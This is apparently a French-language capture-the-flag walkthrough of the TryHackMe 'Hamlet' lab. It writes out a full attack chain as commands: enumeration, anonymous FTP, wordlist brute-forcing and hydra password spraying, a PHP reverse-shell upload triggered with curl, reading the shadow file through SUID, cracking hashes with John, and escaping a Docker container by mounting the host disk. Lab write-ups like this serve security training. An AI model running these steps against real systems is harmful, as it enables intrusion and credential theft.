# TRYHACKME : HAMLET 
<br><br><br>
!['PROFIL'](IMAGES/profil.png)
<br><br>
## TO HACK, OR NOT TO HACK,THAT IS THE QUESTION


### Welcome to Hamlet! 

This is a fairly straightforward CTF-like room in which you will play with an uncommon web application used in linguistic research.<br> You will also learn a little bit about Docker. While there are CTF elements, there are quite a few "real" problems in here. Feel free to explore!



## Answer the questions below

### What is Michael's password?

#### J'ai utilisé mon script pour scanner les ports et découvrir les services (python3 scan_machine.py --host $IP).<br>


!['SCAN'](IMAGES/scan.png)

##### UTILISONS GOBUSTER POUR ÉNUMÉRER LES PAGES  <br><br>

```bash
gobuster dir -u http://$IP -w /usr/share/wordlists/dirb/common.txt -x bak,js,txt,php
```

!['GOBUSTER'](IMAGES/gob_result.png)


```bash
curl http://$IP/robots.txt 
```

!['FLAG1'](IMAGES/firstflag.png)


#### PORT 501 AVEC NETCAT

```bash
nc $IP 501
```
<br>

!['ncimage'](IMAGES/0.png)

On recherche la réponse sur Google : The gallows-maker.

#### CONNEXION FTP (ANON)
```bash
ftp $IP
user : anonymous
pass : anonymous
get password-policy.md
get ufw.status
```
!['POLICY PAGE'](IMAGES/policypass.png)


##### DANS LE CODE SOURCE DE LA PAGE 
<br>

!['source'](IMAGES/curl_page.png)


##### ON RÉCUPÈRE LE FICHIER ET ON SÉLECTIONNE LES MOTS COMPRIS ENTRE 12 ET 14 CARACTÈRES
<br>

```bash
curl -s http://$IP/hamlet.txt | tr '[:upper:]' '[:lower:]' | grep -Eo '[a-zA-Z0-9]{12,14}' | sort -u > pass.txt
```

!['HAMLET'](IMAGES/get_hamlet.png)
<br><br>
BRUTE FORCE DU PAGE DE LOGIN PORT : 8000 <br>
Le nom d'utilisateur ghost est le pseudonyme utilisé par Michael, comme on peut le voir dans le code source de la page.
<br>

```bash
python3 bruteforce.py
 # Note : veuillez changer l'addresse IP
```
<br>

!['brute'](IMAGES/brutef.png)

#### ON SE CONNECTE EN TANT QUE GHOST ET ON CHANGE LE PASS DE L'ADMIN
<br>

!['admin'](IMAGES/adm_compte.png)

ON NAVIGUE DANS LES REP ET ON TOMBE SUR CE TRUC

!['bizarre'](IMAGES/1.png)

```text
Liste d'utilisateur : 
admin
user
ophelia

Copier ces 3 noms dans un fichier pour ensuite teste le pass trouve
```

#### PASSWORD SPRAYING( teste un suel password sur plusieur comptes)

```bash
hydra -L user.txt -p $password ftp://$IP
```
!['brutef'](IMAGES/2.png)

#### flag trouve get flag et cat flag

##### ON RETOURNE SUR LA PAGE PROJET > DOCUMENT > IMPORT (revshell.php)

```text
changer l'addresse IP et le port . ecouter avec netcat
nc -lvnp $port
```
<br>

!['SHELL'](IMAGES/apercushell.png)


PAGE SOURCE DANS SUR PORT 8000 ET DECLENCHEMENT DU SHELL AVEC CURL
<br><br>

!['source'](IMAGES/3.png)
<br><br>


```bash
curl http://$IP:8000/repository/project/0/document/1/source/revshell.php

ON A UN SHELL

find / -type f -name "*flag*" 2>/dev/null
```
<br>

!['root'](IMAGES/7.png)
<br><br>


AVEC LE SUID ON PEUT LIRE LE CONTENU DU FICHIER SHADOW
<br>

!['shadow'](IMAGES/4.png)
<br>

ENSUITE ON PEUT UTILISER JOHN THE RIPPER POUR BRUTEFORCER
<br>

```bash
echo '' > hash.txt
john --format=crypt --wordlist=rockyou.txt hash.txt
```
<br><br>

```text
C'est un hash (hachage cryptographique) de mot de passe généré avec l'algorithme yescrypt (utilisé par défaut sur les systèmes Linux récents comme Debian et Ubuntu).
```
<br><br>

!['john'](IMAGES/5.png)

##### ON A ACCESS ROOT ON SE CONNECTE ET ON RECUP LE FLAG


!['rootflag'](IMAGES/6.png)

#### EVASION DE CONTENEUR 

```bash
ls -l /dev
mkdir /mnt/fsoc
mount /dev/dm-0 /mnt/fsoc
ls /mnt/fsoc/root
```
!['im'](IMAGES/9.png)

!['im2'](IMAGES/10.png)

 DERNIER FLAG 

 !['flag6'](IMAGES/11.png)